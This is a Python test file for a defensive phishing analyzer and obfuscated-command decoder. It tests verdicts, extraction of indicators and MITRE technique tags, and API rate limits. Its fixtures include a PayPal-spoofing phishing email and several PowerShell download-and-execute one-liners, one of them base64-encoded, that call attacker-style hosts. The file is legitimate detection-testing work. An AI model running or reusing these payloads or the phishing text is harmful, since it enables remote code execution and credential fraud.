import base64

from fastapi.testclient import TestClient

from app import config, decoder, email_analyzer
from app.main import app
from .conftest import register

H = {"X-Defynex": "1"}

PHISH = """From: "PayPal Security" <support@paypa1-alerts.xyz>
Reply-To: help@gmail.com
Subject: Urgent: your account will be suspended, verify your password
Authentication-Results: mx.example; spf=fail; dkim=none; dmarc=fail
Received: from [185.201.10.50] by mx.example
Content-Type: text/html

<html><body><a href="http://paypa1-alerts.xyz/login">https://www.paypal.com/verify</a> Act now to confirm your account.</body></html>
"""

GOOD = "From: Alice <alice@company.com>\nSubject: Lunch\nAuthentication-Results: x; spf=pass; dkim=pass; dmarc=pass\n\nLunch at noon?"


def test_email_phishing_detected():
    r = email_analyzer.analyze_email(PHISH)
    assert r["verdict"] == "Likely Phishing" and r["risk_score"] >= 60
    text = " ".join(r["reasons"])
    assert "SPF check FAILED" in text and "actually goes to" in text and "185.201.10.50" in text


def test_email_legit_is_low_risk():
    assert email_analyzer.analyze_email(GOOD)["verdict"] == "Low Risk"


def test_email_body_only_scam_is_flagged():
    r = email_analyzer.analyze_email("Dear user, click here immediately to verify your account http://bit.ly/x")
    assert r["verdict"] in ("Suspicious", "Likely Phishing")


def test_email_risky_attachment():
    raw = ("From: a@b.com\nSubject: Invoice\nMIME-Version: 1.0\nContent-Type: multipart/mixed; boundary=XX\n\n"
           "--XX\nContent-Type: text/plain\n\nsee attached\n--XX\nContent-Type: application/octet-stream\n"
           "Content-Disposition: attachment; filename=\"invoice.pdf.exe\"\n\nMZ\n--XX--\n")
    r = email_analyzer.analyze_email(raw)
    assert any("hides an executable" in x for x in r["reasons"])


def test_decoder_powershell_encoded_command():
    ps = "IEX (New-Object Net.WebClient).DownloadString('http://45.155.205.233/a.ps1')"
    enc = base64.b64encode(ps.encode("utf-16-le")).decode()
    r = decoder.decode(f"powershell -nop -w hidden -enc {enc}")
    assert r["decoded"] and "DownloadString" in r["final"]
    assert r["verdict"] == "Likely Malicious"
    assert any(i["value"] == "45.155.205.233" for i in r["iocs"])
    assert "T1059.001" in r["mitre"]


def test_decoder_layers_and_benign():
    assert decoder.decode("ls -la /home")["verdict"] == "No clear malicious behaviour"
    assert decoder.decode("'IE'+'X' ('ht'+'tp://evil.example/x')")["layers"]
    chars = "+".join(f"[char]{ord(c)}" for c in "iex(iwr http://1.2.3.4/x)")
    assert "iex(iwr" in decoder.decode(chars)["final"]


def test_decoder_is_bounded():
    # A gzip bomb must not blow up memory or hang.
    import gzip
    bomb = base64.b64encode(gzip.compress(b"A" * 50_000_000)).decode()
    r = decoder.decode(bomb)
    assert len(r["final"]) <= 8000


def test_tools_open_without_login_but_need_header():
    c = TestClient(app, base_url="http://localhost")
    assert c.post("/api/tools/email", json={"text": PHISH}).status_code == 403
    r = c.post("/api/tools/email", json={"text": PHISH}, headers=H)
    assert r.status_code == 200 and r.json()["verdict"] == "Likely Phishing"
    r = c.post("/api/tools/decode", json={"text": "whoami /all"}, headers=H)
    assert r.status_code == 200


def test_phishing_explainer_needs_account():
    c = TestClient(app, base_url="http://localhost")
    assert c.post("/api/tools/phishing-explain", json={"text": PHISH}, headers=H).status_code == 401
    h = register(c, "reader@gmail.com")
    r = c.post("/api/tools/phishing-explain", json={"text": PHISH}, headers=h)
    assert r.status_code == 200
    j = r.json()
    assert j["verdict"] == "Likely Phishing" and j["explanation"] and j["what_to_do"]


def test_tool_input_limits_and_rate_limit(monkeypatch):
    c = TestClient(app, base_url="http://localhost")
    big = "A" * (config.MAX_TOOL_CHARS + 1)
    assert c.post("/api/tools/decode", json={"text": big}, headers=H).status_code == 422
    from app import rate_limit
    rate_limit._calls.clear()
    monkeypatch.setattr(config, "ANON_TOOL_LIMIT_PER_HOUR", 2)
    codes = [c.post("/api/tools/decode", json={"text": "whoami"}, headers=H).status_code for _ in range(3)]
    assert codes == [200, 200, 429]
